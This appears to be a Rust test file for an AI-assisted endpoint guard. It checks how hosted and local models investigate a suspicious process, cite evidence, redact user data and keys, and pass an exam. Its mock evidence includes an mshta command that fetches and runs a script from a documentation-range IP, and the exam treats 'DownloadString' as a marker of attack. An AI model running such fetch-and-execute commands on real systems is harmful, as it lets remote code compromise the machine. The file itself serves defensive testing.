use super::*;
use crate::http::{Call, Reply, Trouble as NoReply};
use crate::keys::Memory;
use common::guard::{EvidenceFact, GuardRejection};
use std::collections::VecDeque;

/// Plays a provider: gives out prepared answers and keeps what it was sent.
#[derive(Default, Clone)]
struct Web(Arc<Mutex<WebState>>);

#[derive(Default)]
struct WebState {
    says: VecDeque<Reply>,
    sent: Vec<Sent>,
}

#[derive(Clone)]
struct Sent {
    url: String,
    headers: Vec<(&'static str, String)>,
    body: Value,
}

impl Web {
    fn will_say(&self, status: u16, body: Value) -> &Self {
        self.0.lock().unwrap().says.push_back(Reply {
            status,
            body: body.to_string(),
        });
        self
    }
    fn sent(&self) -> Vec<Sent> {
        self.0.lock().unwrap().sent.clone()
    }
}

impl Http for Web {
    fn send(&self, call: &Call) -> Result<Reply, NoReply> {
        let mut web = self.0.lock().unwrap();
        web.sent.push(Sent {
            url: call.url.clone(),
            headers: call.headers.clone(),
            body: serde_json::from_str(call.body.as_deref().unwrap_or("null")).unwrap(),
        });
        web.says.pop_front().ok_or(NoReply::Unreachable)
    }
}

/// Plays Gemma. Answers from the prompt with a function.
struct Gemma(fn(&str) -> String);

impl Helper for Gemma {
    fn is_ready(&self) -> bool {
        true
    }
    fn ask(&self, _: &str, user: &str, _: &str, _: Duration) -> Result<String, CaseFailure> {
        Ok((self.0)(user))
    }
}

/// Plays `403Service` with one case.
#[derive(Default, Clone)]
struct Pc(Arc<Mutex<PcState>>);

#[derive(Default)]
struct PcState {
    settings: GuardSettings,
    waiting: bool,
    check_ins: Vec<bool>,
    read: Vec<EvidenceKind>,
    verdict: Option<CaseVerdict>,
    failure: Option<CaseFailure>,
}

fn case() -> CaseRecord {
    serde_json::from_value(json!({
        "id": 7, "event_id": "e", "opened_utc": "2026-12-31T20:00:00Z", "trigger": "t",
        "trigger_summary": "s", "program": "mshta.exe", "program_path": "p", "pid": 4,
        "state": "waiting", "frozen": true, "ended": false, "quarantined": false,
        "locked": false,
    }))
    .unwrap()
}

impl Service for Pc {
    fn ask(&self, request: &IpcRequest) -> Result<IpcResponse, String> {
        let mut pc = self.0.lock().unwrap();
        Ok(match request {
            IpcRequest::ClaimCase { take, .. } => {
                pc.check_ins.push(*take);
                let claim = (*take && std::mem::take(&mut pc.waiting)).then(|| CaseClaim {
                    claim: "c".into(),
                    case: case(),
                    seconds_left: 180,
                });
                IpcResponse::CaseClaimed { claim }
            }
            IpcRequest::CaseEvidence { kind, .. } => {
                pc.read.push(*kind);
                IpcResponse::Evidence {
                    facts: vec![EvidenceFact {
                        id: format!("{}.1", kind.as_str()),
                        kind: *kind,
                        label: "Command".into(),
                        value: r"mshta http://198.51.100.7/a C:\Users\kimberly\a.hta --password hunter22".into(),
                    }],
                }
            }
            IpcRequest::SubmitVerdict { verdict, .. } => {
                let kinds: Vec<_> = pc
                    .read
                    .iter()
                    .map(|k| format!("{}.1", k.as_str()))
                    .collect();
                if verdict.cited.iter().any(|id| !kinds.contains(id)) {
                    return Ok(IpcResponse::GuardRejected {
                        error: GuardRejection {
                            code: "bad_verdict".into(),
                            message: "there is no fact like that".into(),
                        },
                    });
                }
                pc.verdict = Some(verdict.clone());
                IpcResponse::Case { case: case() }
            }
            IpcRequest::FailCase { failure, .. } => {
                pc.failure = Some(*failure);
                IpcResponse::Case { case: case() }
            }
            IpcRequest::GetGuard | IpcRequest::SetGuard { .. } => {
                if let IpcRequest::SetGuard { settings } = request {
                    pc.settings = *settings;
                }
                IpcResponse::Guard {
                    status: GuardStatus {
                        settings: pc.settings,
                        ready: true,
                        recorded_starts: 0,
                        cases: Vec::new(),
                        rules: Vec::new(),
                    },
                }
            }
            other => panic!("{other:?}"),
        })
    }
}

const KEY: &str = "sk-test-0123456789";

fn worker(name: &str, web: &Web, pc: &Pc, gemma: fn(&str) -> String) -> Worker {
    let file = std::env::temp_dir()
        .join(format!("403-guard-{name}-{}", std::process::id()))
        .join("choice.json");
    let _ = std::fs::remove_file(&file);
    Worker::new(Parts {
        service: Box::new(pc.clone()),
        http: Box::new(web.clone()),
        helper: Box::new(Gemma(gemma)),
        keys: Box::<Memory>::default(),
        file,
        person: None,
        computer: None,
    })
}

fn choose(worker: &Worker, provider: Provider) {
    worker.parts().keys.save(provider, KEY).unwrap();
    let mut choice = Choice::usual(provider);
    if choice.model.is_empty() {
        choice.model = "qwen3.5:9b".into();
    }
    worker.state().choice = Some(choice);
}

fn verdict(cited: &str) -> Value {
    json!({
        "verdict": "malicious", "confidence": 93, "headline": "It fetched a script",
        "explanation": "mshta.exe ran a script from the web for [person].", "cited": [cited],
        "rule": {"program": "mshta.exe", "parent": "", "folder": "", "command_contains": ["http://198.51.100.7", r"\Users\[person]\"]},
    })
}

/// One wire format: how it asks for a tool, and how it gives a result back.
fn wants(provider: Provider, id: &str, name: &str, input: &Value) -> Value {
    if provider == Provider::Claude {
        json!({"stop_reason": "tool_use", "content": [
            {"type": "thinking", "thinking": "", "signature": "s"},
            {"type": "tool_use", "id": id, "name": name, "input": input},
        ]})
    } else {
        json!({"status": "completed", "output": [
            {"type": "reasoning", "id": "r", "encrypted_content": "x"},
            {"type": "function_call", "call_id": id, "name": name, "arguments": input.to_string()},
        ]})
    }
}

fn run_case(worker: &Worker, pc: &Pc) {
    pc.0.lock().unwrap().waiting = true;
    worker.tick().expect("took the case").join().unwrap();
}

#[test]
fn each_hosted_model_investigates_corrects_itself_and_answers() {
    for provider in [Provider::Claude, Provider::Chatgpt, Provider::Muse] {
        let (web, pc) = (Web::default(), Pc::default());
        web.will_say(
            200,
            wants(
                provider,
                "a",
                "get_evidence",
                &json!({"kinds": ["activity", "history"]}),
            ),
        )
        .will_say(
            200,
            wants(provider, "b", "submit_verdict", &verdict("activity.9")),
        )
        .will_say(
            200,
            wants(provider, "c", "submit_verdict", &verdict("activity.1")),
        );
        let worker = worker(provider.id(), &web, &pc, |_| String::new());
        choose(&worker, provider);
        run_case(&worker, &pc);

        let pc = pc.0.lock().unwrap();
        let said = pc.verdict.clone().expect("a verdict");
        assert_eq!(
            (said.verdict, said.confidence),
            (common::VerdictLevel::Malicious, 93)
        );
        assert_eq!(
            said.explanation,
            "mshta.exe ran a script from the web for kimberly."
        );
        assert_eq!(said.rule.unwrap().command_contains[1], r"\Users\kimberly\");
        assert_eq!(
            pc.read,
            [
                EvidenceKind::Alert,
                EvidenceKind::ProcessTree,
                EvidenceKind::Activity,
                EvidenceKind::History
            ]
        );
        assert_eq!(pc.failure, None);

        let sent = web.sent();
        assert_eq!(sent.len(), 3);
        for call in &sent {
            let all = call.body.to_string();
            assert!(
                !all.contains("kimberly") && !all.contains("hunter22"),
                "{all}"
            );
            assert!(!all.contains(KEY));
            assert!(call.headers.iter().any(|(_, value)| value.contains(KEY)));
        }
        let last = &sent[2].body;
        if provider == Provider::Claude {
            assert_eq!(sent[2].url, "https://api.anthropic.com/v1/messages");
            assert_eq!(last["fallbacks"], "default");
            let talk = last["messages"].as_array().unwrap();
            assert_eq!(talk.len(), 5);
            assert_eq!(talk[1]["content"][0]["type"], "thinking");
            assert_eq!(talk[4]["content"][0]["tool_use_id"], "b");
            assert_eq!(talk[4]["content"][0]["is_error"], true);
        } else {
            assert!(sent[2].url.ends_with("/v1/responses"));
            assert_eq!(last["store"], false);
            let talk = last["input"].as_array().unwrap();
            assert_eq!(talk.len(), 7);
            assert_eq!(talk[1]["type"], "reasoning");
            assert_eq!(talk[6]["call_id"], "b");
            assert!(talk[6]["output"].as_str().unwrap().starts_with("Error"));
        }
    }
}

#[test]
fn models_on_this_pc_get_everything_at_once() {
    for provider in [Provider::Ollama, Provider::LmStudio, Provider::BuiltIn] {
        let (web, pc) = (Web::default(), Pc::default());
        for text in [
            "no idea".to_string(),
            format!("<think>{{</think>```{}```", verdict("file_text.1")),
        ] {
            let message = json!({"role": "assistant", "content": text});
            web.will_say(
                200,
                if provider == Provider::Ollama {
                    json!({"message": message})
                } else {
                    json!({"choices": [{"message": message}]})
                },
            );
        }
        let worker = worker(provider.id(), &web, &pc, |question| {
            assert!(question.contains("[history.1] Command: \"mshta"));
            verdict("history.1").to_string()
        });
        choose(&worker, provider);
        run_case(&worker, &pc);
        assert!(pc.0.lock().unwrap().verdict.is_some());
        assert_eq!(pc.0.lock().unwrap().read.len(), 6);
        if let Some(call) = web.sent().last() {
            assert!(call.url.starts_with("http://127.0.0.1:"));
            assert!(call.headers.is_empty(), "no key for a local model");
            // It stays on this PC, so nothing needs hiding.
            assert!(call.body.to_string().contains("kimberly"));
            assert!(call.body.to_string().contains("could not be used"));
        }
    }
}

#[test]
fn trouble_is_reported_and_stops_the_freezing_for_a_while() {
    for (status, body, expected, pauses) in [
        (
            401,
            json!({"error": {"message": "Incorrect API key provided: sk-abc***"}}),
            CaseFailure::Key,
            true,
        ),
        (
            429,
            json!({"error": {"message": "slow down"}}),
            CaseFailure::Limit,
            true,
        ),
        (
            400,
            json!({"error": {"message": "Your credit balance is too low"}}),
            CaseFailure::Limit,
            true,
        ),
        (
            200,
            json!({"stop_reason": "refusal", "content": []}),
            CaseFailure::Refused,
            false,
        ),
        (
            200,
            json!({"stop_reason": "max_tokens", "content": []}),
            CaseFailure::BadAnswer,
            false,
        ),
    ] {
        let (web, pc) = (Web::default(), Pc::default());
        web.will_say(status, body);
        let worker = worker("trouble", &web, &pc, |_| String::new());
        choose(&worker, Provider::Claude);
        run_case(&worker, &pc);
        assert_eq!(pc.0.lock().unwrap().failure, Some(expected));
        let shown = worker.state().trouble.clone().unwrap();
        assert_eq!(shown.failure, expected);
        assert!(!shown.detail.unwrap_or_default().contains("sk-"));
        let before = pc.0.lock().unwrap().check_ins.len();
        worker.tick();
        let checked_in = pc.0.lock().unwrap().check_ins.len() > before;
        assert_eq!(checked_in, !pauses, "{expected:?}");
    }
}

#[test]
fn a_model_that_never_gives_a_usable_answer_is_stopped() {
    let (web, pc) = (Web::default(), Pc::default());
    for _ in 0..9 {
        web.will_say(200, json!({"stop_reason": "end_turn", "content": [{"type": "text", "text": "It is safe."}]}));
    }
    let worker = worker("talk", &web, &pc, |_| String::new());
    choose(&worker, Provider::Claude);
    run_case(&worker, &pc);
    assert_eq!(pc.0.lock().unwrap().failure, Some(CaseFailure::BadAnswer));
    assert_eq!(web.sent().len(), 3);
}

#[test]
fn a_busy_provider_gets_a_second_try_and_half_answers_are_dropped() {
    let (web, pc) = (Web::default(), Pc::default());
    web.will_say(529, json!({"error": {"message": "overloaded"}}))
        .will_say(200, json!({"stop_reason": "schema_enforcement_failed", "content": [
            {"type": "tool_use", "id": "x", "name": "submit_verdict", "input": verdict("alert.1")},
        ]}))
        .will_say(200, json!({"stop_reason": "tool_use", "content": [
            {"type": "thinking", "thinking": "", "signature": "old"},
            {"type": "text", "text": "a"},
            {"type": "fallback", "from": {"model": "a"}, "to": {"model": "b"}},
            {"type": "thinking", "thinking": "", "signature": "new"},
            {"type": "tool_use", "id": "y", "name": "get_evidence", "input": {"kinds": ["history"]}},
        ]}))
        .will_say(200, wants(Provider::Claude, "z", "submit_verdict", &verdict("alert.1")));
    let worker = worker("busy", &web, &pc, |_| String::new());
    choose(&worker, Provider::Claude);
    run_case(&worker, &pc);
    assert!(pc.0.lock().unwrap().verdict.is_some());
    let last = web.sent().last().unwrap().body.clone();
    let kinds: Vec<_> = last["messages"][1]["content"]
        .as_array()
        .unwrap()
        .iter()
        .map(|part| part["type"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, ["text", "fallback", "thinking", "tool_use"]);
}

fn exam_answer(question: &str) -> Value {
    let attack = question.contains("DownloadString");
    json!({
        "verdict": if attack { "malicious" } else { "benign" }, "confidence": 90,
        "headline": "h", "explanation": "e", "cited": ["alert.1"],
        "rule": {"program": "", "parent": "", "folder": "", "command_contains": []},
    })
}

#[test]
fn a_model_is_used_only_after_it_passes() {
    // Calls everything harmless.
    let (web, pc) = (Web::default(), Pc::default());
    let fooled = worker("fooled", &web, &pc, |_| exam_answer("").to_string());
    let gemma = Choice::usual(Provider::BuiltIn);
    fooled
        .examine(gemma.clone(), String::new(), false)
        .join()
        .unwrap();
    let exam = fooled.state().exam.clone().unwrap();
    assert_eq!(
        (exam.passed, exam.answers[0].right, exam.answers[1].right),
        (false, false, true)
    );
    assert_eq!(fooled.state().choice, None);
    assert!(!pc.0.lock().unwrap().settings.enabled);

    let good = worker("good", &web, &pc, |question| {
        exam_answer(question).to_string()
    });
    good.examine(gemma.clone(), String::new(), false)
        .join()
        .unwrap();
    assert!(good.state().exam.clone().unwrap().passed);
    assert!(pc.0.lock().unwrap().settings.enabled);
    // The next start of 403 still knows it.
    let again = worker_at(&good, &web, &pc);
    assert_eq!(again.state().choice, Some(gemma));
}

fn worker_at(like: &Worker, web: &Web, pc: &Pc) -> Worker {
    Worker::new(Parts {
        service: Box::new(pc.clone()),
        http: Box::new(web.clone()),
        helper: Box::new(Gemma(|_| String::new())),
        keys: Box::<Memory>::default(),
        file: like.parts().file.clone(),
        person: None,
        computer: None,
    })
}

#[test]
fn a_key_is_saved_only_when_it_works_and_never_shown() {
    let (web, pc) = (Web::default(), Pc::default());
    let worker = worker("key", &web, &pc, |_| String::new());
    let claude = Choice::usual(Provider::Claude);
    web.will_say(401, json!({"error": {"message": "bad key"}}));
    worker
        .examine(claude.clone(), KEY.into(), true)
        .join()
        .unwrap();
    assert_eq!(worker.parts().keys.load(Provider::Claude), None);
    assert_eq!(worker.status()["exam"]["trouble"]["failure"], "key");

    for question in ["DownloadString", ""] {
        web.will_say(
            200,
            wants(
                Provider::Claude,
                "a",
                "submit_verdict",
                &exam_answer(question),
            ),
        );
    }
    worker.examine(claude, KEY.into(), true).join().unwrap();
    let status = worker.status();
    assert_eq!(status["exam"]["passed"], true);
    assert_eq!(status["saved_keys"], json!(["claude"]));
    assert!(!status.to_string().contains(KEY));
    let on_disk = std::fs::read_to_string(&worker.parts().file).unwrap();
    assert!(!on_disk.contains(KEY));

    let bad = Ask::Models {
        provider: Provider::Claude,
        key: Some("two words".into()),
    };
    assert!(worker.answer(bad).is_err());
}

#[test]
fn only_models_that_fit_are_offered() {
    let web = Web::default();
    let ids = |names: &[&str]| json!({"data": names.iter().map(|id| json!({"id": id})).collect::<Vec<_>>()});
    for (provider, all, fit) in [
        (
            Provider::Claude,
            vec!["claude-3-haiku", "claude-opus-5-6", "claude-haiku-5-5"],
            vec!["claude-opus-5-6", "claude-haiku-5-5"],
        ),
        (
            Provider::Chatgpt,
            vec!["gpt-4o", "gpt-6.2-sol", "gpt-6-audio", "dall-e"],
            vec!["gpt-6.2-sol"],
        ),
        (
            Provider::Muse,
            vec!["muse-spark-1.3-contributor", "muse-spark-1.3"],
            vec!["muse-spark-1.3"],
        ),
    ] {
        web.will_say(200, ids(&all));
        assert_eq!(wire::models(&web, provider, KEY).unwrap(), fit);
    }
    web.will_say(
        200,
        json!({"models": [{"name": "qwen3.5:9b"}, {"name": "nomic-embed-text"}]}),
    );
    assert_eq!(
        wire::models(&web, Provider::Ollama, "").unwrap(),
        ["qwen3.5:9b"]
    );
}
